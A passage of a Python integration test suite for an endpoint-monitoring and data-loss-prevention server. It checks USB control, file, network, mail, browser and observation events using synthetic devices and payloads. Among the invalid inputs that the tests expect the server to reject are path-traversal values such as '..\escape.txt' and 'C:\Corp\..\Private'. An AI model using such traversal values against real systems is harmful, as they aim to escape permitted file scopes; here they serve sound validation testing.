           coverage["linux-logfile"]["count"] == 1 and coverage["linux-window"]["count"] == 1 and
           coverage["linux-tty"]["count"] == 1 and coverage["linux-clipboard"]["count"] == 1 and
           coverage["linux-session"]["count"] == 1,
           "Linux sources appear in coverage with heartbeat status")

    token_mac = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5, "group": group})["token"]
    mac = call("POST", "/enroll", data={"token": token_mac, "hostname": "macos-test",
               "os": "macOS test", "version": "0.24.0", "platform": "macos"})
    mac_key = mac["deviceToken"]
    mac_events = [
        dict(base_event, id=str(uuid.uuid4()), category="application", source="macos-window",
             action="foreground-observed", result="observed",
             context={"application": "safari", "wmClass": "com.apple.Safari"}),
        dict(base_event, id=str(uuid.uuid4()), category="file", source="macos-file", action="file-created",
             result="observed", context={"scopeId": "docs", "relativePath": "notes.txt",
                                         "policyVersion": str(policy["version"])}),
        dict(base_event, id=str(uuid.uuid4()), category="process", source="macos-tty", action="command-observed",
             result="observed", context={"application": "zsh", "tty": "history", "commandText": "ls -la"}),
    ]
    accepted = call("POST", "/device/events", key=mac_key, data={"events": mac_events})
    expect(accepted == {"accepted": 3, "discarded": 0, "duplicates": 0}, "macOS agent events accepted")
    mac_details = call("GET", "/fleet/devices/" + mac["deviceId"], actor="admin")
    expect(mac_details["sourceKind"] == "macos" and mac_details["hostname"] == "macos-test",
           "macOS device is visible in fleet details")
    # Unix events are visible through the timeline device filter as well.
    timeline = call("GET", params("/events", deviceId=device["deviceId"], category="process"), actor="analyst")
    expect([row["id"] for row in timeline] == [tty_event["id"]],
           "Linux device events are returned by device filter")


def verify_usb_control(call, item):
    group = "usb-control-fixture"
    base = dict(enabled=True, categories=["usb"], applications=["*"], description="Synthetic USB control",
                group=group, contact="")
    call("POST", "/policies", actor="owner", status=400, data=dict(base, categories=["file"], usbControlEnabled=True))
    call("POST", "/policies", actor="owner", status=400, data=dict(base, usbControlMode="deny"))
    call("POST", "/policies", actor="owner", status=400, data=dict(base, usbAllowedDevices=["vid:xyz"]))
    call("POST", "/policies", actor="owner", status=400, data=dict(base, usbAllowedClasses=["floppy"]))
    call("POST", "/policies", actor="owner", status=400, data=dict(base, usbExceptedUsers=["bad user"]))
    policy = call("POST", "/policies", actor="owner", data=dict(base, usbControlEnabled=True, usbControlMode="block",
        usbAllowedDevices=["SERIAL123", "vid:1234:ABCD", "id:USB\\VID_1234&PID_ABCD\\SERIAL123"],
        usbAllowedClasses=["flash"], usbExceptedUsers=["S-1-5-21-1-2-3-1001", "W002\\user1"]))
    expect(policy["usbControlEnabled"] is True and policy["usbControlMode"] == "block" and
           policy["usbAllowedDevices"][1] == "vid:1234:abcd" and
           policy["usbAllowedClasses"] == ["flash"] and len(policy["usbExceptedUsers"]) == 2,
           "USB control policy fields are normalized and saved")
    presets = call("GET", "/policies/presets", actor="owner")
    dlp = next(row for row in presets if row["key"] == "dlp-standard")
    basic = next(row for row in presets if row["key"] == "basic-audit")
    expect(dlp["usbControlEnabled"] is True and dlp["usbControlMode"] == "monitor" and
           basic["usbControlEnabled"] is False, "policy presets carry USB control defaults")
    rules = call("GET", "/rules/presets", actor="owner")
    expect(any(row["key"] == "usb-device-blocked" and row["category"] == "usb" for row in rules) and
           any(row["key"] == "usb-file-copied" and row["category"] == "usb" for row in rules) and
           any(row["key"] == "usb-write-blocked" and row["category"] == "usb" for row in rules),
           "USB rule presets are available")
    token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5, "group": group})["token"]
    device = call("POST", "/enroll", data={"token": token, "hostname": "usb-control-test",
                  "os": "Windows test", "version": "0.21.0"})
    key = device["deviceToken"]
    sid = "S-1-5-21-1-2-3-3001"
    base_ctx = {"deviceClass": "flash", "deviceInstanceId": r"USBSTOR\DISK&VEN_TEST\SERIAL123",
                "volumeSerial": "1A2B3C4D", "hardwareSerial": "SERIAL123", "vidPid": "VID_1234&PID_ABCD",
                "mountPoint": "F:\\", "volumeLabel": "SYNTHETIC", "fileSystem": "FAT32",
                "totalBytes": "1024", "usbPolicyMode": "block", "usbDecision": "allowed"}
    mounted = dict(item, id=str(uuid.uuid4()), category="usb", source="windows-usb-control", account=sid,
                   session="2", action="usb-volume-mounted", result="observed", context=dict(base_ctx))
    blocked = dict(mounted, id=str(uuid.uuid4()), action="usb-device-blocked",
                   context=dict(base_ctx, deviceClass="external-disk", deviceInstanceId=r"USBSTOR\DISK&VEN_TEST\SERIAL456",
                                volumeSerial="22334455", hardwareSerial="SERIAL456", usbPolicyMode="block", usbDecision="blocked"))
    readonly = dict(mounted, id=str(uuid.uuid4()), action="usb-device-readonly",
                    context=dict(base_ctx, volumeSerial="33445566", usbPolicyMode="readonly", usbDecision="readonly"))
    copied = dict(mounted, id=str(uuid.uuid4()), action="usb-file-copied",
                  context=dict(base_ctx, relativePath=r"Docs\file.txt", fileName="file.txt", fileSize="12",
                               mediaType="text/plain", initiatorPid="5151", initiatorApplication="explorer.exe",
                               initiatorSource="etw"))
    blocked_write = dict(mounted, id=str(uuid.uuid4()), action="usb-write-blocked",
                         context=dict(base_ctx, usbPolicyMode="readonly", usbDecision="readonly",
                                      relativePath=r"Docs\blocked.txt", fileName="blocked.txt",
                                      initiatorPid="5252", initiatorApplication="notepad.exe",
                                      initiatorSource="etw"))
    mtp = dict(mounted, id=str(uuid.uuid4()), action="usb-volume-mounted",
               context=dict(base_ctx, deviceClass="mtp", deviceInstanceId=r"USB\VID_1234&PID_ABCD\PHONE",
                            volumeSerial="MTP:abcdef", hardwareSerial="PHONE", mountPoint="",
                            usbPolicyMode="monitor", usbDecision="monitored"))
    invalid = [
        dict(mounted, id=str(uuid.uuid4()), context=dict(base_ctx, deviceClass="floppy")),
        dict(mounted, id=str(uuid.uuid4()), context=dict(base_ctx, vidPid="VID_12&PID_34")),
        dict(mounted, id=str(uuid.uuid4()), context=dict(base_ctx, totalBytes="nan")),
        dict(mounted, id=str(uuid.uuid4()), context=dict(base_ctx, mountPoint="F:\\Windows")),
        dict(blocked, id=str(uuid.uuid4()), context=dict(blocked["context"], usbDecision="allowed")),
        dict(readonly, id=str(uuid.uuid4()), context=dict(readonly["context"], usbDecision="blocked")),
        dict(copied, id=str(uuid.uuid4()), context=dict(copied["context"], relativePath=r"..\escape.txt")),
        dict(copied, id=str(uuid.uuid4()), context={k: v for k, v in copied["context"].items() if k != "fileSize"}),
        dict(mounted, id=str(uuid.uuid4()), context=dict(base_ctx, usbDecision="unknown")),
        dict(blocked_write, id=str(uuid.uuid4()), context={k: v for k, v in blocked_write["context"].items()
                                                          if k != "initiatorSource"}),
        dict(blocked_write, id=str(uuid.uuid4()), context=dict(blocked_write["context"], usbDecision="allowed")),
        dict(blocked_write, id=str(uuid.uuid4()), context=dict(blocked_write["context"], initiatorPid="abc")),
        dict(copied, id=str(uuid.uuid4()), context=dict(copied["context"], initiatorSource="active-user-fallback")),
    ]
    response = call("POST", "/device/events", key=key,
                    data={"events": [mounted, blocked, readonly, copied, blocked_write, mtp] + invalid})
    expect(response == {"accepted": 6, "discarded": len(invalid), "duplicates": 0},
           f"typed USB control contract: {response}")
    stored = {row["id"]: row for row in call("GET", params("/events", deviceId=device["deviceId"]), actor="analyst")}
    expect(stored[blocked["id"]]["actionLabel"] == "Заблокирован носитель SYNTHETIC" and
           stored[copied["id"]]["context"]["relativePath"] == r"Docs\file.txt" and
           stored[copied["id"]]["initiatorProcessId"] == 5151 and
           stored[copied["id"]]["initiatorApplication"] == "explorer.exe" and
           stored[copied["id"]]["initiatorSource"] == "etw" and
           stored[blocked_write["id"]]["actionLabel"] == "Попытка записи на заблокированный внешний носитель" and
           stored[blocked_write["id"]]["initiatorProcessId"] == 5252 and
           stored[blocked_write["id"]]["initiatorApplication"] == "notepad.exe" and
           stored[blocked_write["id"]]["context"]["relativePath"] == r"Docs\blocked.txt" and
           stored[mtp["id"]]["context"]["deviceClass"] == "mtp",
           "USB control events are displayed with labels, initiator metadata and evidence")
    media = call("GET", "/external-media", actor="analyst")
    expect(isinstance(call("GET", "/external-media", actor="admin"), list),
           "admin role can read external media registry as shown in console")
    flash = next(row for row in media if row["volumeSerial"] == "1A2B3C4D")
    expect(flash["deviceClass"] == "flash" and flash["hardwareSerial"] == "SERIAL123" and
           flash["vidPid"] == "VID_1234&PID_ABCD" and flash["volumeLabel"] == "SYNTHETIC" and
           flash["lastHostname"] == "usb-control-test" and flash["lastAccount"] == sid and
           flash["accessMode"] == "default", "external media registry tracks mounted volumes")
    expect(any(row["volumeSerial"] == "22334455" and row["deviceClass"] == "external-disk" for row in media) and
           any(row["deviceClass"] == "mtp" and row["volumeSerial"] == "MTP:abcdef" for row in media),
           f"external media registry classifies USB disks and MTP devices: {media}")
    media_path = "/external-media/" + flash["id"]
    call("PATCH", media_path, actor="analyst", status=403,
         data={"ownerLabel": "Owner", "description": "Fixture", "accessMode": "readonly"})
    call("PATCH", media_path, actor="owner", status=400,
         data={"ownerLabel": "Owner", "description": "Fixture", "accessMode": "deny"})
    call("PATCH", "/external-media/" + str(uuid.uuid4()), actor="owner", status=404,
         data={"ownerLabel": "Owner", "description": "Fixture", "accessMode": "readonly"})
    call("PATCH", media_path, actor="owner", status=204,
         data={"ownerLabel": "Owner", "description": "Synthetic media", "accessMode": "readonly"})
    updated = next(row for row in call("GET", "/external-media", actor="analyst") if row["id"] == flash["id"])
    expect(updated["ownerLabel"] == "Owner" and updated["description"] == "Synthetic media" and
           updated["accessMode"] == "readonly", "external media registry updates owner and access mode")
    delivered = call("GET", "/device/policy", key=key)
    expect(any(rule["serial"] == "1A2B3C4D" and rule["mode"] == "readonly"
               for rule in delivered.get("usbMediaRules", [])), "device policy carries VNI access overrides")
    call("POST", "/device/heartbeat", key=key, status=204,
         data={"version": "0.21.0", "policyVersion": policy["version"], "queueDepth": 0, "error": "",
               "sourceStatus": {"usb-control": "blocking", "usb-device": "disabled"}})
    now = dt.datetime.now(dt.timezone.utc)
    window = {"from": (now - dt.timedelta(minutes=1)).isoformat(), "to": (now + dt.timedelta(minutes=1)).isoformat()}
    coverage = {row["source"]: row for row in call("GET", params("/events/coverage/" + device["deviceId"], **window),
                                                    actor="analyst")["sources"]}
    expect(coverage["usb-control"]["count"] == 6 and coverage["usb-control"]["status"] == "blocking" and
           coverage["usb-device"]["status"] == "disabled",
           "USB control channel has coverage counts and diagnostics")


def verify_windows_assets(call, item):
    scope = "native-assets"
    group = {"group": scope}
    settings = dict(enabled=True, categories=["file", "usb"], applications=["notepad.exe"],
                    description="Scoped endpoint file and USB audit", **group)
    for bad_scope in ("test|C:\\", r"test|\\remote\corp", r"test|C:\Corp\..\Private",
                      r"test|C:\Corp\Docs", r"bad key|C:\Corp\Docs"):
        invalid = [bad_scope, r"test|D:\Other\Docs"] if bad_scope == r"test|C:\Corp\Docs" else [bad_scope]
        call("POST", "/policies", actor="owner", status=400, data=dict(settings, fileScopes=invalid))
    policy = call("POST", "/policies", actor="owner", data=dict(settings, fileScopes=[r"corp|C:\Corporate\Docs"]))
    token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5, **group})["token"]
    device = call("POST", "/enroll", data={"token": token, "hostname": "native-assets-test",
                  "os": "Windows test", "version": "0.6.0"})
    context = {"eventId": "4663", "recordId": "200", "scopeId": "corp", "relativePath": r"Reports\example.txt",
               "accessMask": "0x3", "policyVersion": str(policy["version"]), "application": "notepad.exe"}
    row = dict(item, id=str(uuid.uuid4()), category="file", source="windows-file-audit",
               account="S-1-5-21-1-2-3-1000", session="0x1f", action="file-read-written", result="success",
               context=dict(context, reason="unapproved diagnostic text", originHost="fake-host"))
    usb = dict(item, id=str(uuid.uuid4()), category="usb", source="windows-usb-audit", action="usb-disk-recognized",
               result="success", account=None, session=None,
               context={"eventId": "6416", "recordId": "201", "protocol": "usbstor"})
    invalid = [dict(row, id=str(uuid.uuid4()), context=dict(context, **override)) for override in (
        {"scopeId": "other"}, {"relativePath": r"C:\Corporate\Docs\example.txt"},
        {"relativePath": r"..\sibling.txt"}, {"accessMask": "0x8"},
        {"policyVersion": str(policy["version"] - 1)})]
    invalid.extend([dict(row, id=str(uuid.uuid4()), result="failure"),
                    dict(usb, id=str(uuid.uuid4()), account=row["account"]),
                    dict(usb, id=str(uuid.uuid4()), source="different-source")])
    match = dict(category="file", field="action", mode="equals", pattern=row["action"], severity="medium")
    detection = call("POST", "/rules", actor="owner", data=dict(match, effect="detect", label="Endpoint detection"))
    block = call("POST", "/rules", actor="owner", data=dict(match, effect="block", label="Gateway filter"))
    response = call("POST", "/device/events", key=device["deviceToken"], data={"events": [row, usb] + invalid})
    expect(response == {"accepted": 2, "discarded": len(invalid), "duplicates": 0}, "typed Windows file/USB contract")
    events = {entry["id"]: entry for entry in call("GET", params("/events", subjectDeviceId=device["deviceId"]), actor="analyst")}
    expect(events[row["id"]]["context"] == context and events[usb["id"]]["context"] == usb["context"] and
           events[usb["id"]]["account"] is None, "file metadata and machine-only USB attribution")
    incident_rules = {incident["ruleId"] for incident in call("GET", "/incidents", actor="analyst")
                      if incident["eventId"] == row["id"]}
    expect(detection["id"] in incident_rules and block["id"] not in incident_rules,
           "endpoint observation triggers detection and cannot be reported as a gateway block")
    for rule in (detection, block):
        call("POST", "/rules/" + rule["id"] + "/disable", actor="owner", status=204)


def verify_observations(call, device_id, key, item, now):
    actor = "S-1-5-21-1-2-3-5432"
    endpoint = "/events/coverage/" + device_id
    observation = dict(item, account=actor, session="2", source="windows-session", action="foreground-observed",
                       result="observed", context={"application": "synthetic.exe", "activityState": "idle", "durationMs": "6000"})
    first = dict(observation, id=str(uuid.uuid4()), occurredAt=(now - dt.timedelta(seconds=3)).isoformat())
    second = dict(observation, id=str(uuid.uuid4()), occurredAt=now.isoformat())
    session = dict(first, id=str(uuid.uuid4()), category="session", action="session-observed",
                   context={"activityState": "idle", "durationMs": "6000"})
    full_segment = dict(session, id=str(uuid.uuid4()), occurredAt=now.isoformat(),
                        context={"activityState": "active", "durationMs": "1200000"})
    invalid = dict(first, id=str(uuid.uuid4()), context=dict(first["context"], durationMs="1200001"))
    forged = dict(first, id=str(uuid.uuid4()), source="different-source")
    malformed = dict(session, id=str(uuid.uuid4()), session="0x1f")
    legacy = dict(first, id=str(uuid.uuid4()), action="foreground-left",
                  context={"application": "synthetic.exe", "seconds": "300"})
    call("GET", endpoint, actor="admin", status=403)
    window = {"from": (now - dt.timedelta(seconds=5)).isoformat(), "to": now.isoformat(), "account": actor}
    before = call("GET", params(endpoint, **window), actor="analyst")
    expect(not before["observations"], "legacy events do not supply estimated durations")
    collected = call("POST", "/device/events", key=key,
                     data={"events": [first, second, session, full_segment, invalid, forged, malformed, legacy, first]})
    expect(collected == {"accepted": 5, "discarded": 3, "duplicates": 1},
           "strict Windows observation projection accepts the full 20-minute segment")
    policy = call("GET", "/device/policy", key=key)
    call("POST", "/device/heartbeat", key=key, status=204,
         data={"version": "0.3.0", "policyVersion": policy["version"], "queueDepth": 0,
               "sourceStatus": {"focus": "ready", "session": "sampling-gap", "windows-administration": "access-denied"}})
    coverage = call("GET", params(endpoint, **window), actor="analyst")
    expect({(row["application"], row["activityState"]): row["durationMs"] for row in coverage["observations"]} ==
           {("synthetic.exe", "idle"): 5000, ("", "idle"): 2000, ("", "active"): 5000},
           "duration clips to period and unions overlapping records")
    stored = call("GET", params("/events", deviceId=device_id, category="session"), actor="analyst")
    expect(any(row["id"] == full_segment["id"] and row["context"]["durationMs"] == "1200000" for row in stored),
           "20-minute observation is stored in PostgreSQL")
    sources = {row["source"]: row for row in coverage["sources"]}
    expect(sources["focus"]["count"] == 3 and sources["session"]["status"] == "sampling-gap" and
           sources["windows-administration"]["status"] == "access-denied" and sources["windows-administration"]["count"] == 0,
           "current diagnostics are independent of period counts and attributable to the registered device")
    other = call("GET", params(endpoint, **{**window, "account": actor + "1"}), actor="analyst")
    expect(not other["observations"] and all(row["count"] == 0 for row in other["sources"]),
           "account selection cannot inherit another account's records or intervals")



def verify_network_channels(call, item, now):
    group = "network-channels"
    base = dict(enabled=True, categories=["network", "mail", "browser", "messenger"], applications=["*"],
                description="Synthetic network, mail and web channels", group=group, contact="")
    for override in ({"networkExcludedApplications": ["chrome"]},
                     {"networkExcludedDomains": ["bad domain"]},
                     {"networkMaxEventsPerMinute": 10},
                     {"webCommunicationHosts": ["-bad.example"]}):
        call("POST", "/policies", actor="owner", status=400, data=dict(base, **override))
    policy = call("POST", "/policies", actor="owner", data=dict(base,
        networkExcludedApplications=["excluded.exe"], networkExcludedDomains=["*.Ignored.Example"],
        networkMaxEventsPerMinute=120, webCommunicationHosts=["chat.example.test"]))
    expect(policy["networkExcludedApplications"] == ["excluded.exe"] and
           policy["networkExcludedDomains"] == ["ignored.example"] and
           policy["webCommunicationHosts"] == ["chat.example.test"] and
           policy["networkMaxEventsPerMinute"] == 120,
           "network policy fields are normalized and saved")
    presets = call("GET", "/policies/presets", actor="owner")
    dlp = next(row for row in presets if row["key"] == "dlp-standard")
    basic = next(row for row in presets if row["key"] == "basic-audit")
    expect("network" in dlp["categories"] and "mail" in dlp["categories"] and "messenger" in dlp["categories"] and
           dlp["networkMaxEventsPerMinute"] == 300 and dlp["webCommunicationHosts"] == [] and
           basic["networkMaxEventsPerMinute"] == 300, "policy presets carry network channel defaults")
    rules = call("GET", "/rules/presets", actor="owner")
    expect(any(row["key"] == "mail-with-attachment" and row["category"] == "mail" for row in rules) and
           any(row["key"] == "messenger-keyword" and row["category"] == "messenger" for row in rules) and
           any(row["key"] == "network-vpn" and row["category"] == "network" for row in rules),
           "network, mail and messenger rule presets are available")

    token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5, "group": group})["token"]
    device = call("POST", "/enroll", data={"token": token, "hostname": "network-test",
                  "os": "Windows test", "version": "0.21.0"})
    key = device["deviceToken"]
    sid = "S-1-5-21-1-2-3-4001"
    mail_rule = call("POST", "/rules", actor="owner", data=dict(label="Mail body detection", category="mail",
        field="messageText", mode="contains", pattern="Тело письма", severity="medium", effect="detect"))
    vpn_rule = call("POST", "/rules", actor="owner", data=dict(label="VPN connection", category="network",
        field="networkService", mode="equals", pattern="vpn", severity="high", effect="detect"))
    base_event = dict(item, occurredAt=now.isoformat(), account=sid, session="2", result="observed")
    connection = dict(base_event, id=str(uuid.uuid4()), category="network", source="windows-network",
                      action="connection-opened", context={"protocol": "tcp", "application": "chrome.exe",
                      "processId": "1234", "remoteAddress": "203.0.113.10", "remotePort": "443",
                      "localPort": "50000", "networkService": "https"})
    vpn = dict(connection, id=str(uuid.uuid4()), context={"protocol": "udp", "application": "openvpn.exe",
               "processId": "4321", "remoteAddress": "198.51.100.20", "remotePort": "1194",
               "localPort": "51000", "networkService": "vpn"})
    udp = dict(base_event, id=str(uuid.uuid4()), category="network", source="windows-network",
               action="udp-endpoint-observed", context={"protocol": "udp", "application": "powershell.exe",
               "processId": "2468", "localAddress": "0.0.0.0", "localPort": "5353", "networkService": "dns"})
    dns = dict(base_event, id=str(uuid.uuid4()), category="network", source="windows-network",
               action="dns-query", context={"domain": "Example.COM", "queryType": "A"})
    mail = dict(base_event, id=str(uuid.uuid4()), category="mail", source="windows-mail",
                action="mail-message", context={"application": "thunderbird.exe", "direction": "incoming",
                "protocol": "imap", "sender": "sender@example.test", "recipients": "user1@example.test",
                "subject": "Проверка", "messageText": "Тело письма", "attachmentCount": "1",
                "attachmentNames": "report.pdf"})
    invalid = [
        dict(connection, id=str(uuid.uuid4()), context=dict(connection["context"], remotePort="0")),
        dict(connection, id=str(uuid.uuid4()), context=dict(connection["context"], remoteAddress="not-an-ip")),
        dict(connection, id=str(uuid.uuid4()), context=dict(connection["context"], networkService="unknown")),
        dict(connection, id=str(uuid.uuid4()), context=dict(connection["context"], application="excluded.exe")),
        dict(udp, id=str(uuid.uuid4()), context=dict(udp["context"], protocol="tcp")),
        dict(udp, id=str(uuid.uuid4()), context=dict(udp["context"], localAddress="not-an-ip")),
        dict(udp, id=str(uuid.uuid4()), context=dict(udp["context"], localPort="0")),
        dict(dns, id=str(uuid.uuid4()), context={"domain": "sub.ignored.example", "queryType": "A"}),
        dict(dns, id=str(uuid.uuid4()), context={"domain": "bad domain", "queryType": "A"}),
        dict(mail, id=str(uuid.uuid4()), context=dict(mail["context"], direction="sideways")),
        dict(mail, id=str(uuid.uuid4()), context=dict(mail["context"], application="not-an-exe")),
        dict(mail, id=str(uuid.uuid4()), source="other-source"),
        dict(mail, id=str(uuid.uuid4()), context={"application": "thunderbird.exe", "direction": "incoming",
             "protocol": "imap"}),
    ]
    response = call("POST", "/device/events", key=key,
                    data={"events": [connection, vpn, udp, dns, mail] + invalid})
    expect(response == {"accepted": 5, "discarded": len(invalid), "duplicates": 0},
           f"typed network, DNS and mail contract: {response}")
    stored = {row["id"]: row for row in call("GET", params("/events", deviceId=device["deviceId"]), actor="analyst")}
    expect(stored[dns["id"]]["context"] == {"domain": "example.com", "queryType": "A"} and
           stored[mail["id"]]["context"]["messageText"] == "Тело письма" and
           stored[mail["id"]]["context"]["attachmentNames"] == "report.pdf" and
           stored[connection["id"]]["context"]["networkService"] == "https",
           "network, DNS and mail metadata are normalized and preserved")
    expect(stored[mail["id"]]["actionLabel"] == "Письмо в почтовом клиенте" and
           stored[dns["id"]]["actionLabel"] == "Выполнен DNS-запрос" and
           stored[udp["id"]]["context"]["localAddress"] == "0.0.0.0" and
           "UDP-сокет приложения" in stored[udp["id"]]["actionLabel"],
           "network, UDP and mail actions have labels and normalized metadata")
    incidents = {row["ruleId"] for row in call("GET", "/incidents", actor="analyst")}
    expect(mail_rule["id"] in incidents and vpn_rule["id"] in incidents,
           "mail content and network service rules create incidents")
    for rule in (mail_rule, vpn_rule):
        call("POST", "/rules/" + rule["id"] + "/disable", actor="owner", status=204)

    browser = call("POST", "/sources", actor="admin", data={"name": "Web channel source", "kind": "browser"})
    browser_id = browser["deviceId"]
    browser_key = browser["deviceToken"]
    call("PATCH", "/devices/" + browser_id + "/group", actor="admin", status=204, data={"group": group})
    call("PUT", "/sources/" + browser_id + "/browser-binding", actor="admin", status=204,
         data={"deviceId": device["deviceId"], "configuredAccount": "TEST\\Browser"})
    browser_base = dict(id=str(uuid.uuid4()), occurredAt=dt.datetime.now(dt.timezone.utc).isoformat(),
                        source="managed-browser", account="ignored", session="ignored", result="observed")
    downloaded = dict(browser_base, category="browser", action="file-downloaded", context={
        "requestUrl": "https://files.example.test/report.pdf", "fileName": "report.pdf", "fileSize": "1024",
        "mediaType": "application/pdf"})
    uploaded = dict(browser_base, id=str(uuid.uuid4()), category="browser", action="file-uploaded", context={
        "pageUrl": "https://portal.example.test/upload", "fileName": "report.pdf", "fileSize": "1024",
        "mediaType": "application/pdf"})
    form = dict(browser_base, id=str(uuid.uuid4()), category="browser", action="form-submitted", context={
        "pageUrl": "https://portal.example.test/form", "formAction": "https://portal.example.test/submit",
        "formMethod": "POST", "formFieldCount": "2", "formFields": "email,text"})
    messenger = dict(browser_base, id=str(uuid.uuid4()), category="messenger", action="messenger-message", context={
        "pageUrl": "https://chat.example.test/room", "service": "CHAT.Example.Test", "direction": "outgoing",
        "messageText": "Синтетическое сообщение", "attachmentCount": "1", "attachmentNames": "doc.txt"})
    invalid_browser = [
        dict(downloaded, id=str(uuid.uuid4()), context=dict(downloaded["context"], fileName="../escape.pdf")),
        dict(form, id=str(uuid.uuid4()), context=dict(form["context"], formMethod="PATCH")),
        dict(form, id=str(uuid.uuid4()), context=dict(form["context"], formFields="EMAIL, text")),
        dict(messenger, id=str(uuid.uuid4()), context=dict(messenger["context"],
             pageUrl="https://other.example.test/room", service="other.example.test")),
        dict(messenger, id=str(uuid.uuid4()), context={k: v for k, v in messenger["context"].items() if k != "messageText"}),
        dict(messenger, id=str(uuid.uuid4()), source="windows-network"),
    ]
    response = call("POST", "/device/events", key=browser_key,
                    data={"events": [downloaded, uploaded, form, messenger] + invalid_browser})
    expect(response == {"accepted": 4, "discarded": len(invalid_browser), "duplicates": 0},
           f"browser transfer, form and web messenger contract: {response}")
    browser_rows = {row["id"]: row for row in call("GET", params("/events", deviceId=browser_id), actor="analyst")}
    expect(browser_rows[messenger["id"]]["context"]["service"] == "chat.example.test" and
           browser_rows[messenger["id"]]["eventHostname"] == "network-test" and
           browser_rows[messenger["id"]]["configuredAccount"] == "TEST\\Browser" and
           browser_rows[messenger["id"]]["subjectAttribution"] == "configured-browser-binding" and
           browser_rows[downloaded["id"]]["context"]["fileName"] == "report.pdf",
           "browser communication events keep only validated metadata and server-side attribution")
    call("POST", "/device/heartbeat", key=key, status=204,
         data={"version": "0.21.0", "policyVersion": policy["version"], "queueDepth": 0, "error": "",
               "sourceStatus": {"network": "ready", "mail": "ready"}})
    window = {"from": (now - dt.timedelta(minutes=1)).isoformat(), "to": (now + dt.timedelta(minutes=1)).isoformat()}
    coverage = {row["source"]: row for row in call("GET", params("/events/coverage/" + device["deviceId"], **window),
                                                    actor="analyst")["sources"]}
    expect(coverage["network"]["count"] == 4 and coverage["network"]["status"] == "ready" and
           coverage["mail"]["count"] == 1 and coverage["mail"]["status"] == "ready",
           "network and mail channels have coverage counts and diagnostics")
    case = call("POST", "/cases", actor="owner", status=201, data=dict(title="Network and mail report",
                description="Fixture", basis="Synthetic test", severity="low"))
    call("POST", "/cases/" + case["id"] + "/events", actor="owner", status=204, data={"eventId": mail["id"]})
    html = call("GET", "/cases/" + case["id"] + "/report?format=html&preset=management", actor="owner", binary=True).decode("utf-8")
    expect("Сеть, почта и веб-коммуникации" in html and "user1@example.test" in html and "Тело письма" in html,
           "case report includes the network and mail section with details")

def verify_browser_binding(call):
    def station(hostname):
        token = call("POST", "/enrollment-tokens", actor="admin", data={"minutes": 5})["token"]
        return call("POST", "/enroll", data=dict(token=token, hostname=hostname, os="Windows test",
                                                version="0.2.0"))["deviceId"]

    first = station("browser-subject-a")
    second = station("browser-subject-b")
    browser = call("POST", "/sources", actor="admin", data={"name": "Managed browser binding test", "kind": "browser"})
    source_id = browser["deviceId"]
    token = browser["deviceToken"]
    binding = "/sources/" + source_id + "/browser-binding"
    call("PATCH", "/devices/" + source_id + "/group", actor="admin", status=204, data={"group": "timeline-collectors"})
    before_binding = dt.datetime.now(dt.timezone.utc).isoformat()

    def observe(when=None, event_id=None):
        event = dict(id=event_id or str(uuid.uuid4()), occurredAt=when or dt.datetime.now(dt.timezone.utc).isoformat(),
                     category="browser", source="managed-browser", action="page-opened", result="observed",
                     account="client-claimed-logon", session="client-claimed-session", subjectDeviceId=second,
                     configuredAccount="client-claimed-assignment", context={"pageUrl": "https://support.example.test/synthetic-test"})
        response = call("POST", "/device/events", key=token, data={"events": [event]})
        expect(response["duplicates" if event_id else "accepted"] == 1, "browser event fixture stored or deduplicated")
        return event["id"]

    def assignment():
        sources = call("GET", "/sources", actor="admin")
        return next(row for row in sources if row["id"] == source_id).get("browserBinding")

    old_event = observe(before_binding)
    configured = "TEST\\Browser.Assigned"
    data = {"deviceId": first, "configuredAccount": configured}
    call("PUT", binding, actor="analyst", status=403, data=data)
    call("PUT", binding, key=token, status=401, data=data)
    call("PUT", binding, actor="admin", status=404, data={"deviceId": source_id})
    call("PUT", binding, actor="admin", status=204, data=data)
    saved = assignment()
    expect(saved["deviceId"] == first and saved["configuredAccount"] == configured and saved["active"], "managed binding saved")
    call("PUT", binding, actor="admin", status=204, data=data)
    expect(assignment() == saved, "repeating the same binding preserves its effective time")
    arrived_late = observe(before_binding)
    first_event = observe()
    observe(event_id=old_event)

    call("PUT", binding, actor="admin", status=204, data={"deviceId": second})
    second_event = observe()
    call("POST", "/devices/" + second + "/revoke", actor="admin", status=204)
    expect(assignment()["active"] is False, "revoked target marked inactive")
    call("PUT", binding, actor="admin", status=404, data={"deviceId": second})
    after_revoke = observe()
    call("DELETE", binding, actor="admin", status=204)
    expect(assignment() is None, "cleared current binding")
    after_clear = observe()

    delivered = {row["id"]: row for row in call("GET", params("/events", deviceId=source_id), actor="analyst")}
    for event_id in (old_event, arrived_late, after_revoke, after_clear):
        expect(all(delivered[event_id][key] is None for key in ("eventHostname", "subjectDeviceId", "configuredAccount",
                                                                 "subjectAttribution")), "unbound events stay unbound")
    expect(all(row["account"] is None and row["session"] is None for row in delivered.values()),
           "browser-reported account or session never supplies observed identity")
    expect(all(row["context"] == {"pageUrl": "https://support.example.test/synthetic-test"} for row in delivered.values()),
           "browser telemetry keeps only the page URL")
    one = delivered[first_event]
    expect(one["deviceId"] == source_id and one["deliveryHostname"] == "Managed browser binding test" and
           one["subjectDeviceId"] == first and one["eventHostname"] == "browser-subject-a" and
           one["configuredAccount"] == configured and one["subjectAttribution"] == "configured-browser-binding",
           "historical browser subject is a distinct, immutable server assignment")
    expect(delivered[second_event]["subjectDeviceId"] == second and delivered[second_event]["configuredAccount"] is None,
           "target change and omitted account captured for subsequent event")
    pc_lookup = call("GET", "/events/subjects?q=browser-subject-a", actor="analyst")
    expect([row["deviceId"] for row in pc_lookup["devices"]] == [first], "subject search includes browser-only observation")
    accounts = call("GET", params("/events/subjects", q="test\\browser.ass"), actor="analyst")
    expect(accounts["accounts"] == [] and [row["configuredAccount"] for row in accounts["configuredAccounts"]] == [configured],
           "configured account appears in a separate lookup group")
    expect(call("GET", params("/events", account=configured), actor="analyst") == [], "configured login does not match observed login")
    filters = dict(subjectDeviceId=first, configuredAccount=configured.lower())
    expect([row["id"] for row in call("GET", params("/events", **filters), actor="analyst")] == [first_event],
           "browser appears in exact computer and configured-account slice")
    counts = call("GET", params("/events/activity", **filters), actor="analyst")
    expect(len(counts) == 1 and counts[0]["count"] == 1, "activity counts the same subject slice")

    case = call("POST", "/cases", actor="owner", status=201, data=dict(title="Browser binding report",
                description="Configured subject", basis="Synthetic test", severity="low"))
    path = "/cases/" + case["id"]
